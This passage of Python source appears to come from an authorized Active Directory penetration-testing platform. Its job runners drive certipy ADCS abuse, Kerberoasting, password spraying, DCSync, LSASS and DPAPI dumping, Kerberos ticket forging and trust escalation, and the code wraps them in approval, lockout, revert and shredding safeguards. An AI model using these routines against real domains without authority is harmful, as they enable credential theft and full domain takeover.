            after = await gate()
            if job["status"] == "done" and (reason := _egress_broke(lock, after)):
                job.update(status="failed", users=[], hashes=[], stderr=reason + "Result discarded; run it again.")
        except Exception as exc:  # the fix: a parse/IO error must fail the job, not wedge it in "running"
            job.update(status="failed", users=[], hashes=[], stderr=job.get("stderr") or f"enum failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_certipy(job: dict, workdir: Path, req: certipy.CertipyFindRequest, lock: dict) -> None:
        """Run `certipy find -vulnerable` and keep the parsed findings. Authenticated (the login
        is in the argv, masked on the job) but read-only: it enumerates ADCS, writes nothing.
        Mirrors run_enum's shape; the output is a list of vulnerable templates/CAs, not a zip."""
        try:
            out = await _exec(job, certipy.build_argv(req), workdir=workdir)
            if out is None:
                return
            findings = [f.model_dump() for f in certipy.parse_findings(out)]
            if not findings and (why := _tool_failure(out, starting="Got error")):
                # certipy find prints "[-] Got error: ..." and exits 0 when it cannot reach the CA
                if job["status"] != "cancelled":
                    job.update(status="failed", stderr=job.get("stderr") or why)
                return
            job["findings"] = findings
            if job["status"] != "cancelled":
                job["status"] = "done"
            # If the egress adapter changed or went away during the run, discard: the enumeration
            # may have left by another path and must not be trusted.
            after = await gate()
            if job["status"] == "done" and (reason := _egress_broke(lock, after)):
                job.update(status="failed", findings=[], stderr=reason + "Result discarded; run it again.")
        except Exception as exc:  # a parse/IO error must fail the job, not wedge it in "running"
            job.update(status="failed", findings=[], stderr=job.get("stderr") or f"certipy find failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_certipy_esc(job: dict, workdir: Path, req: certipy.CertipyReqRequest, lock: dict) -> None:
        """ADCS exploitation: `certipy req` mints a cert by abusing an ESC, then (by default)
        `certipy auth` uses it to recover the victim's NT hash + a TGT. INTRUSIVE (the core resolved
        approval before dispatch; the runner enforces the hard DENY floor at the endpoint). BOTH tools
        write key material to disk IN THE CLEAR (the PFX, the ccache), so the workdir is tmpfs-preferring
        and SHREDDED in finally. The minted PFX (base64) and the NT hash go out to the core for the
        depot; they are never in the job's argv, stderr, or the evidence log."""
        out_base = str(workdir / "minted")
        try:
            obo_pfx = None
            if req.is_esc3():
                # ESC3 step 1: mint the Certificate-Request-Agent cert. It only co-signs step 2 (never
                # authenticates), so collect its PFX path and feed it to the on-behalf-of request.
                agent_base = str(workdir / "agent")
                agent_out = await _exec(job, certipy.build_req_argv(req.agent_request(), out_base=agent_base),
                                        workdir=workdir)
                if agent_out is None:
                    return
                ap = certipy.parse_req_outcome(agent_out)
                agent_pfx = next((p for p in sorted(workdir.rglob("*.pfx"))
                                  if ap.get("pfx_path") and p.name == Path(ap["pfx_path"]).name), None)
                if agent_pfx is None or not agent_pfx.is_file():
                    if job["status"] != "cancelled":
                        job.update(status="failed",
                                   stderr=job.get("stderr") or "ESC3: the enrollment-agent cert was not minted")
                    return
                obo_pfx = str(agent_pfx)
            req_out = await _exec(job, certipy.build_req_argv(req, out_base=out_base, obo_pfx=obo_pfx),
                                  workdir=workdir)
            if req_out is None:
                return
            parsed = certipy.parse_req_outcome(req_out)
            result: dict = {"minted": False, "authenticated": False, "pfx_b64": None, "pfx_name": None,
                            "nt_hash": None, "lm_hash": None, "upn": None}
            pfxs = sorted(workdir.rglob("*.pfx"))
            declared = parsed.get("pfx_path")
            pfx_file = next((p for p in pfxs if declared and p.name == Path(declared).name), pfxs[-1] if pfxs else None)
            if pfx_file and pfx_file.is_file():
                result["pfx_b64"] = base64.b64encode(pfx_file.read_bytes()).decode("ascii")
                result["pfx_name"] = pfx_file.name
                result["minted"] = True
            if not result["minted"]:
                if job["status"] != "cancelled":
                    job.update(status="failed", stderr=job.get("stderr") or "certipy req minted no certificate")
                return
            if req.authenticate:
                auth_argv = certipy.build_auth_argv(pfx_path=str(pfx_file), dc_ip=req.dc_ip)
                auth_out = await _exec(job, auth_argv, workdir=workdir)
                if auth_out is None:
                    return
                a = certipy.parse_auth_outcome(auth_out)
                result.update(nt_hash=a["nt_hash"], lm_hash=a["lm_hash"], upn=a["upn"],
                              authenticated=bool(a["nt_hash"]))
            job["esc"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (reason := _egress_broke(lock, after)):
                job.update(status="failed", esc={}, stderr=reason + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", esc={}, stderr=job.get("stderr") or f"certipy req/auth failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)  # the minted PFX + the TGT ccache are clear on disk: overwrite then remove
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_certipy_adwrite(job: dict, workdir: Path, req: certipy.CertipyAdWriteRequest, lock: dict) -> None:
        """ADCS AD-WRITE exploitation: modify the directory/CA to open an enrollment window, mint
        through it, then RESTORE -- all in this one job. INTRUSIVE (the core resolved approval; the
        runner holds the hard DENY floor at the endpoint). The window is open only between setup and
        teardown. The auto-revert is RUN here; if it fails, the job still reports the loot but flags
        revert_failed + the exact manual command so the directory is never left silently misconfigured.

        Order: (esc9/10) read original UPN -> setup write -> [req+auth mint] -> teardown restore.
        BOTH the minted PFX and the TGT ccache are written to disk in the clear, so the workdir is
        tmpfs-preferring and SHREDDED in finally; the PFX (base64) and NT hash leave only to the core."""
        out_base = str(workdir / "minted")
        backup_base = str(workdir / certipy.ADWRITE_BACKUP_STEM)  # esc4 config backup, shredded with workdir
        v = req.variant
        result: dict = {
            "variant": v.value, "setup_ok": False, "setup_detail": "", "minted": False,
            "authenticated": False, "pfx_b64": None, "pfx_name": None, "nt_hash": None, "lm_hash": None,
            "upn": None, "original_upn": None, "reverted": False, "revert_detail": "",
            "revert_failed": False, "manual_revert": None, "change": {},
        }
        setup_done = False
        try:
            # 1. UPN-swap family (esc9/esc10/esc16): read the controlled account's current UPN so the
            #    teardown can restore it.
            if v in certipy._UPN_SWAP_VARIANTS:
                read_out = await _exec(job, certipy.build_adwrite_read_argv(req), workdir=workdir)
                if read_out is None:
                    return
                result["original_upn"] = certipy.parse_adwrite_read(read_out).get("original_upn")

            # 2. THE WRITE. On failure, nothing was changed (one LDAP/RPC modify) -> no teardown.
            setup_out = await _exec(job, certipy.build_adwrite_setup_argv(req, backup_base=backup_base),
                                    workdir=workdir)
            if setup_out is None:
                return
            sp = certipy.parse_adwrite_phase(setup_out, variant=v, phase="setup")
            result["setup_ok"], result["setup_detail"] = sp["ok"], sp["detail"]
            if not sp["ok"]:
                if job["status"] != "cancelled":
                    job.update(status="failed", stderr=job.get("stderr") or "AD-write setup did not apply")
                return
            setup_done = True  # the window is now OPEN; teardown must run in finally-or-here

            # 3. mint through the window (esc4, esc7-enable, esc7-issue_request, esc9/10/16). The bare
            #    officer/manager GRANT mints nothing -- it is a revertible grant only.
            if req.mints():
                await _adwrite_mint(job, req, result, workdir, out_base)

            # 4. TEARDOWN -- close the window. Always attempted once setup applied.
            await _adwrite_teardown(job, req, result, workdir, backup_base)
            setup_done = False  # teardown ran; finally need not repeat it

            result["change"] = _adwrite_change_record(req, result)
            job["adwrite"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (reason := _egress_broke(lock, after)):
                job.update(status="failed", adwrite={}, stderr=reason + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", adwrite={},
                       stderr=job.get("stderr") or f"certipy AD-write failed: {exc}")
        finally:
            # If the window was opened but teardown never ran (an exception between setup and teardown),
            # try HARD to close it now; whatever happens, record the manual command so it is never lost.
            if setup_done:
                try:
                    await _adwrite_teardown(job, req, result, workdir, backup_base)
                except Exception:
                    result["revert_failed"] = True
                if result.get("revert_failed"):
                    result.setdefault("manual_revert",
                                      certipy.manual_revert_command(req, original_upn=result.get("original_upn")))
                    job["adwrite"] = result
            procs.pop(job["id"], None)
            _shred(workdir)  # minted PFX + ccache + esc4 config backup are clear on disk: overwrite then remove
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def _adwrite_mint(job: dict, req: certipy.CertipyAdWriteRequest, result: dict,
                            workdir: Path, out_base: str) -> None:
        """Mint the cert through the open window and authenticate it. For esc7 issue_request this is the
        pending-request -> `ca -issue-request` -> `req -retrieve` chain (the officer grant in setup lets
        us approve it); every other variant is a plain req + auth. Fills result in place."""
        req_req = req.to_req_request(**_adwrite_req_secret(req))
        if req.is_esc7_issue():
            sub_out = await _exec(job, certipy.build_req_argv(req_req, out_base=out_base), workdir=workdir)
            if sub_out is None:
                return
            sub = certipy.parse_req_submission(sub_out)
            rid = sub.get("request_id")
            if rid is None:
                return  # no request id: nothing to issue/retrieve
            if sub.get("pending"):
                # approve it as the officer we just became, then retrieve the issued cert (certipy
                # pairs it with the private key saved in the workdir at submit time).
                issue_out = await _exec(job, certipy.build_ca_issue_request_argv(req, request_id=rid),
                                        workdir=workdir)
                if issue_out is None or not certipy.parse_ca_issue(issue_out)["ok"]:
                    return
                req_out = await _exec(job, certipy.build_req_argv(req_req, out_base=out_base, retrieve_id=rid),
                                      workdir=workdir)
            else:
                req_out = sub_out  # issued immediately (no approval needed) -- cert already written
        else:
            req_out = await _exec(job, certipy.build_req_argv(req_req, out_base=out_base), workdir=workdir)
        if req_out is None:
            return
        parsed = certipy.parse_req_outcome(req_out)
        pfxs = sorted(workdir.rglob("*.pfx"))
        declared = parsed.get("pfx_path")
        pfx_file = next((p for p in pfxs if declared and p.name == Path(declared).name),
                        pfxs[-1] if pfxs else None)
        if pfx_file and pfx_file.is_file():
            result["pfx_b64"] = base64.b64encode(pfx_file.read_bytes()).decode("ascii")
            result["pfx_name"] = pfx_file.name
            result["minted"] = True
            auth_out = await _exec(job, certipy.build_auth_argv(pfx_path=str(pfx_file), dc_ip=req.dc_ip),
                                   workdir=workdir)
            if auth_out is not None:
                a = certipy.parse_auth_outcome(auth_out)
                result.update(nt_hash=a["nt_hash"], lm_hash=a["lm_hash"], upn=a["upn"],
                              authenticated=bool(a["nt_hash"]))

    async def _adwrite_teardown(job: dict, req: certipy.CertipyAdWriteRequest, result: dict,
                                workdir: Path, backup_base: str) -> None:
        """Run the revert and record whether it closed the window. A failed revert is LOUD: it sets
        revert_failed + the exact masked manual command, and leaves reverted False so the core keeps
        the ChangeRecord open and warns the operator -- never a silent misconfigured directory."""
        argv = certipy.build_adwrite_teardown_argv(
            req, backup_base=backup_base, original_upn=result.get("original_upn"))
        td_out = await _exec(job, argv, workdir=workdir)
        if td_out is None:
            result["revert_failed"] = True
            result["manual_revert"] = certipy.manual_revert_command(req, original_upn=result.get("original_upn"))
            return
        tp = certipy.parse_adwrite_phase(td_out, variant=req.variant, phase="teardown")
        result["reverted"], result["revert_detail"] = tp["ok"], tp["detail"] or "restore applied"
        if not tp["ok"]:
            result["revert_failed"] = True
            result["manual_revert"] = certipy.manual_revert_command(req, original_upn=result.get("original_upn"))

    def _adwrite_req_secret(req: certipy.CertipyAdWriteRequest) -> dict:
        """The one secret keyword to re-assemble the mint's req request from the AD-write request."""
        if req.password is not None:
            return {"password": req.password}
        if req.nt_hash is not None:
            return {"nt_hash": req.nt_hash, "lm_hash": req.lm_hash}
        if req.aes_key is not None:
            return {"aes_key": req.aes_key}
        return {"use_ccache": True}

    def _adwrite_change_record(req: certipy.CertipyAdWriteRequest, result: dict) -> dict:
        """METADATA-ONLY description of the AD write + how to undo it, for the ChangeRecord. Never a
        secret. revert_hint is the masked manual command; reverted reflects the in-run auto-revert."""
        v = req.variant
        if v is certipy.AdWriteVariant.esc4:
            kind, obj, value = "template_overwrite", req.template or "", "ESC1 default configuration"
        elif v is certipy.AdWriteVariant.esc7:
            right = req.esc7_right.value if req.esc7_right else ""
            obj = req.esc7_template if req.esc7_right is certipy.Esc7Right.enable_template else req.ca
            kind, value = f"ca_{right}", result.get("setup_detail", "")
        else:
            kind, obj, value = "account_upn_swap", req.target_account or "", req.victim_upn or ""
        return {"kind": kind, "object": obj, "value": value,
                "revert_hint": certipy.manual_revert_command(req, original_upn=result.get("original_upn")),
                "reverted": bool(result.get("reverted"))}

    async def run_kerberoast(job: dict, workdir: Path, req: kerberoast.KerberoastRequest, lock: dict) -> None:
        """Run a NetExec Kerberoast and keep the TGS hashes. Authenticated (the login is in the
        argv, masked on the job), writes nothing to the directory. Mirrors run_enum: the output
        is crackable $krb5tgs$ hashes, which go out to the core for the depot, never the log."""
        try:
            outfile = workdir / "tgs.txt"
            out = await _exec_nxc(job, kerberoast.build_argv(req, outfile=str(outfile)), workdir=workdir)
            if out is None:
                return
            if outfile.exists():
                out += "\n" + outfile.read_text(encoding="utf-8", errors="replace")
            hashes = kerberoast.parse_kerberoast(out)
            job["hashes"] = hashes
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (reason := _egress_broke(lock, after)):
                job.update(status="failed", hashes=[], stderr=reason + "Result discarded; run it again.")
        except Exception as exc:  # a parse/IO error must fail the job, not wedge it in "running"
            job.update(status="failed", hashes=[], stderr=job.get("stderr") or f"kerberoast failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_spray(job: dict, workdir: Path, req: spray.SprayRequest, lock: dict) -> None:
        """Password spray behind a structural lockout guard. Authenticated as no-one yet: the
        candidate secret is in the argv (masked on the job), tried once against each account.

        The lockout governor runs first, for this job as for every job that logs in: it reads
        the domain's policy, counts what has already been sent to each account, and hands this
        job the accounts that still have room. The rest are skipped and named on the job."""
        secrets = {value for value in (req.password, req.nt_hash, req.lm_hash) if value}
        for digest in (req.nt_hash, req.lm_hash):
            if digest:
                secrets.update((digest.lower(), digest.upper()))
        try:
            # The governor ran before this, in the job's supervisor: it read the policy, judged
            # each account against the ledger and wrote down the ones that may be tried. Only
            # those are sprayed. No permit means the governor did not run, and nothing is sent.
            permit = permits.get(job["id"])
            if permit is None:
                job.update(status="failed", valid=[], stderr="lockout guard: no permit for this job. Nothing was sprayed.")
                return
            allowed = {account.name for account in permit.sent}
            users = [user for user in req.users if lockout.account_name(user) in allowed]
            if not users:
                job.update(status="failed", valid=[], stderr="lockout guard: no account has room. Nothing was sprayed.")
                return
            req = req.model_copy(update={"users": users})
            userfile = workdir / "users.txt"
            userfile.write_text("\n".join(req.users) + "\n", encoding="utf-8")
            out = await _exec_nxc(job, spray.build_argv(req, userfile=str(userfile)), workdir=workdir, redact=secrets)
            if out is None:
                return
            valid = spray.parse_spray(out)
            job["valid"] = valid
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", valid=[], stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", valid=[], stderr=_star(job.get("stderr") or f"spray failed: {exc}", secrets))
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_gpp(job: dict, workdir: Path, req: gpp.GppRequest, lock: dict) -> None:
        """Read (and, for cpassword, decrypt) Group Policy Preferences credentials from SYSVOL.
        Authenticated read, writes nothing to the directory. Runs each requested module as a
        separate nxc invocation; the plaintext credentials go out to the core for the depot, never
        the log (handled like the AS-REP/Kerberoast hashes)."""
        try:
            creds: list[dict] = []
            for module in req.modules:
                out = await _exec_nxc(job, gpp.build_argv(req, module), workdir=workdir)
                if out is None:
                    return  # _exec already failed the job
                if module is gpp.Module.password:
                    for c in gpp.parse_gpp_password(out):
                        creds.append({"account": c["account"], "password": c["password"],
                                      "realm": req.domain, "source": module.value})
                else:
                    for c in gpp.parse_gpp_autologin(out):
                        creds.append({"account": c["account"], "password": c["password"],
                                      "realm": c.get("realm") or req.domain, "source": module.value})
            job["creds"] = creds
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", creds=[], stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", creds=[], stderr=job.get("stderr") or f"gpp failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_spider(job: dict, workdir: Path, req: spider.SpiderRequest, lock: dict) -> None:
        """Read-only SMB share crawl (spider_plus). Writes the module's JSON index to a throwaway
        folder, reads it back, and returns the interesting-file FINDINGS (paths + sizes + severity,
        never file contents; nothing is downloaded). Authenticated; the login is masked on the job."""
        try:
            out = await _exec_nxc(job, spider.build_argv(req, output_folder=str(workdir)), workdir=workdir)
            if out is None:
                return
            findings: list[dict] = []
            for index_file in sorted(workdir.glob("*.json")):
                try:
                    index = json.loads(index_file.read_text(encoding="utf-8", errors="replace"))
                except ValueError:
                    continue
                findings += spider.parse_spider(index, host=index_file.stem)
            job["findings"] = findings
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", findings=[], stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", findings=[], stderr=job.get("stderr") or f"spider failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_dcsync(job: dict, workdir: Path, req: dcsync.DcsyncRequest, lock: dict) -> None:
        """Dump NTDS over DRSUAPI (DCSync). The output is every NT hash in the domain; it is parsed
        in memory, the parsed hashes go back to the core for the depot, and the RAW output is never
        written to disk here and never stored on the job (only the masked argv + parsed hashes are).
        Authenticated with a privileged login, masked on the job."""
        try:
            out = await _exec_nxc(job, dcsync.build_argv(req), workdir=workdir)
            if out is None:
                return
            hashes = dcsync.parse_ntds(out)  # `out` (raw hashes) stays local to this function
            job["hashes"] = hashes
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", hashes=[], stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", hashes=[], stderr=job.get("stderr") or f"dcsync failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_ldap_enum(job: dict, workdir: Path, req: ldap_enum.LdapEnumRequest, lock: dict) -> None:
        """Read-only LDAP recon via `nxc ldap -M <module>`. Authenticated, writes nothing. The parsed
        result splits loggable metadata from secret-bearing values (LAPS passwords, user descriptions);
        both come back to the core, which stores the secrets in the depot and logs only the metadata.
        No recovered value is written to disk here (the tool prints to stdout, parsed in memory)."""
        try:
            out = await _exec_nxc(job, ldap_enum.build_argv(req), workdir=workdir)
            if out is None:
                return
            job["ldap_enum"] = ldap_enum.parse_ldap_enum(req.module, out)
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", ldap_enum={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", ldap_enum={}, stderr=job.get("stderr") or f"ldap enum failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_lsass(job: dict, workdir: Path, req: lsass.LsassRequest, lock: dict) -> None:
        """Dump LSASS on a host with NetExec (lsassy/nanodump/procdump/handlekatz) and keep the
        recovered logon credentials and cached Kerberos tickets. Authenticated with a privileged
        login (masked on the job); the creds are parsed from stdout in memory and go back to the
        core for the depot, never the log. The workspace is on disk and shredded: the dump modules
        pull the whole LSASS dump back to the runner (never deleting that copy themselves)."""
        try:
            out = await _exec_nxc(job, lsass.build_argv(req, workdir=str(workdir)), workdir=workdir)
            if out is None:
                return
            job["lsass"] = lsass.parse_lsass(out) + lsass.collect_tickets(workdir)
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", lsass=[], stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", lsass=[], stderr=job.get("stderr") or f"lsass dump failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_dpapi(job: dict, workdir: Path, req: dpapi.DpapiRequest, lock: dict) -> None:
        """Extract DPAPI secrets on a host with NetExec (`--dpapi` decrypts browser/RDP/credential
        secrets; `-M dpapi_hash` dumps crackable masterkey hashes). Authenticated (login masked on the
        job); the recovered secrets and hashes are parsed from stdout in memory and go back to the core
        for the depot, never the log."""
        try:
            out = await _exec_nxc(job, dpapi.build_argv(req), workdir=workdir)
            if out is None:
                return
            job["dpapi"] = dpapi.parse_dpapi(out)
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", dpapi=[], stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", dpapi=[], stderr=job.get("stderr") or f"dpapi dump failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_ticketer(job: dict, workdir: Path, req: ticketer.TicketerRequest, lock: dict) -> None:
        """Forge a Kerberos ticket (ticketer.py). Secrets (signing key(s); for diamond/sapphire the
        requester's login) are in the argv only. The forged ccache is KEY MATERIAL: read it,
        base64-encode, return for the depot, then SHRED."""
        try:
            out = await _exec(job, ["ticketer.py", *ticketer.build_argv(req)], workdir=workdir)
            if out is None:
                return
            parsed = ticketer.parse_ticketer(out)
            result: dict = {"saved": parsed["saved"], "ccache_b64": None, "ccache_name": None,
                            "error": parsed.get("error")}
            if parsed["saved"] and parsed["ccache"]:
                expected = ticketer.ccache_path(req)
                cc = next((p for p in sorted(workdir.rglob("*.ccache"))
                           if p.name == expected), None)
                if cc and cc.is_file():
                    result["ccache_b64"] = base64.b64encode(cc.read_bytes()).decode("ascii")
                    result["ccache_name"] = cc.name
            job["ticketer"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", ticketer={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", ticketer={}, stderr=job.get("stderr") or f"ticketer failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_web(job: dict, workdir: Path, req: web.WebRequest, lock: dict) -> None:
        """Pure-Python HTTP/API inspection (probe, map, request). No subprocess and no shell: the
        module talks HTTP itself, never follows a redirect on its own, and scrubs every form of the
        injected Depot secret before the result is handed back. The workspace is unused and is
        shredded by the supervisor like every job's."""
        try:
            result = await web.inspect(req)
            job["web"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", web={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:  # noqa: BLE001 -- a job failure is the job's, never a wedge
            job.update(status="failed", web={}, stderr=job.get("stderr") or f"web inspection failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_plugin(job: dict, workdir: Path, req: PluginRequest, plugin: plugins.Plugin,
                         runs: list[tuple[str | None, list[str]]], lock: dict) -> None:
        """Run a verified plugin: its entrypoint and the rendered tokens, one process for each run,
        never through a shell. The depot secret goes into the one environment variable the plugin
        named and nowhere else, and every form of it is starred out of what the plugin printed.

        A run that fails or times out does not fail the job: the runs so far come back with how
        each ended, because a plugin that got as far as starting may have changed something, and
        the core has to hear of it to keep it on the left-open list. Only a job in which nothing
        ran at all (the entrypoint could not be started, or the plugin changed before its first
        run) ends failed."""
        secrets = web.secret_forms(req.secret or "")
        secret_env = {plugin.secret_env: req.secret} if plugin.secret_env and req.secret else {}
        limit = min(plugin.timeout_s, settings.job_timeout_s)
        done: list[dict] = []
        try:
            for target, argv in runs:
                if job["status"] == "cancelled":
                    break
                command = plugin.command(argv)
                if os.name == "nt" and plugin.entrypoint_path.suffix.lower() == ".py":
                    command = [sys.executable, *command]  # no interpreter line on Windows (a development host)
                row = {"target": target, "returncode": None, "stdout": "", "stderr": "",
                       "truncated": False, "timed_out": False, "error": None}
                try:
                    # Verified once more, at the last moment before each start: a plan for many
                    # targets runs for a while, and every one of its runs starts the files that
                    # were approved or does not start.
                    await asyncio.to_thread(plugins.verify_plugin, plugin)
                except plugins.PluginError as exc:
                    row["error"] = f"not started: {exc}"
                    done.append(row)
                    break
                try:
                    proc = await asyncio.create_subprocess_exec(
                        *command,
                        cwd=str(workdir),
                        env={**tool_env(workdir), **secret_env},
                        start_new_session=True,  # a process group of its own: a timeout stops what it started too
                        stdin=asyncio.subprocess.DEVNULL,
                        stdout=asyncio.subprocess.PIPE,
                        stderr=asyncio.subprocess.PIPE,
                    )
                except OSError as exc:
                    row["error"] = ("could not start the entrypoint (it must be executable and begin with an "
                                    f"interpreter line): {exc.strerror or type(exc).__name__}")
                    done.append(row)
                    break
                procs[job["id"]] = proc
                out, err = bytearray(), bytearray()
                # Both streams are read while the plugin runs, so it never blocks on a full pipe.
                readers = [asyncio.ensure_future(_read_capped(proc.stdout, out, PLUGIN_OUTPUT_CAP)),
                           asyncio.ensure_future(_read_capped(proc.stderr, err, PLUGIN_OUTPUT_CAP))]
                try:
                    try:
                        await asyncio.wait_for(proc.wait(), limit)
                        row["returncode"] = proc.returncode
                    except asyncio.TimeoutError:
                        kill_process_group(proc)
                        await proc.wait()
                        row.update(timed_out=True, error=f"timed out after {limit} s")
                    read, unread = await asyncio.wait(readers, timeout=PLUGIN_DRAIN_S)
                    row["truncated"] = bool(unread) or any(
                        task.exception() is None and task.result() for task in read)
                except BaseException:
                    kill_process_group(proc)  # the job itself was stopped: nothing it started stays
                    raise
                finally:
                    for task in readers:
                        task.cancel()
                    procs.pop(job["id"], None)
                row["stdout"] = web.scrub(bytes(out).decode("utf-8", errors="replace"), secrets)
                row["stderr"] = web.scrub(bytes(err).decode("utf-8", errors="replace"), secrets)
                done.append(row)
                if row["timed_out"]:
                    break  # the runs after a hung one are not started
            if done and all(row["returncode"] is None and not row["timed_out"] for row in done):
                job.update(status="failed", plugin={}, stderr=done[0]["error"] or "the plugin did not start")
                return
            job["plugin"] = {"plugin_id": plugin.id, "version": plugin.version, "digest": plugin.digest,
                             "output_mode": plugin.output_mode, "cleanup": req.cleanup, "runs": done}
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                left = ("" if req.cleanup or plugin.cleanup_argv_template is None else
                        " The plugin did run: what it left on the target is NOT tracked. Run its cleanup "
                        "(run_plugin, the same targets and arguments, cleanup true).")
                job.update(status="failed", plugin={}, stderr=broke + "Result discarded; run it again." + left)
        except Exception as exc:  # noqa: BLE001 -- a job failure is the job's, never a wedge
            job.update(status="failed", plugin={},
                       stderr=web.scrub(f"plugin {plugin.id} failed: {type(exc).__name__}: {exc}", secrets))

    async def run_trust_abuse(job: dict, workdir: Path, req: trust_abuse.TrustAbuseRequest, lock: dict) -> None:
        """Child-to-forest escalation (raiseChild.py dump path). Authenticated with a child DA login
        (masked). The dumped hashes are parsed from stdout and go back for the depot; the optional
        golden ticket ccache is base64'd and SHREDDED."""
        try:
            out = await _exec(job, trust_abuse.build_argv(req), workdir=workdir)
            if out is None:
                return
            parsed = trust_abuse.parse_trust_abuse(out)
            result: dict = {"dumped": parsed["dumped"], "enterprise_admin": parsed["enterprise_admin"],
                            "forest": parsed["forest"], "target": parsed["target"]}
            if req.ticket_path:
                tp = workdir / req.ticket_path
                if tp.is_file():
                    result["ticket_b64"] = base64.b64encode(tp.read_bytes()).decode("ascii")
                    result["ticket_name"] = tp.name
            job["trust_abuse"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", trust_abuse={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", trust_abuse={}, stderr=job.get("stderr") or f"trust abuse failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_crack(job: dict, workdir: Path, req: cracker.CrackRequest) -> None:
        """Crack the request's hashes with hashcat, one run per hashcat mode, for as long as hashcat
        runs. This is the one job with no timeout: a dictionary run should not be cut off, and
        hashcat sets no limit either. It ends when every hash is cracked or the wordlist is
        exhausted, when the operator stops the plan, or when the core stops asking about it.

        Each password hashcat writes is read out of its outfile while the run goes on and put on
        the job (`job["crack"]`); the core reads that as it polls and stores it in the depot at
        once. So stopping the plan loses nothing that was found. The hash files, the outfile and
        hashcat's own session files are all inside the workspace, which goes when the job ends.
        Nothing is sent to any target."""
        result = job["crack"]
        job["polled"] = time.monotonic()
        out = ""
        stopped = {}

        async def unwatched() -> None:
            while True:
                await asyncio.sleep(_CRACK_UNWATCHED_S / 10)
                if time.monotonic() - job["polled"] >= _CRACK_UNWATCHED_S:
                    # Said once the tool's own error output has been read: _exec writes that over
                    # the stderr, and this reason is the one that matters.
                    stopped["why"] = (
                        f"stopped: nothing asked about this job for {_CRACK_UNWATCHED_S} seconds, so "
                        "the core that started it is gone and nothing would have stored what it found")
                    job["status"] = "cancelled"
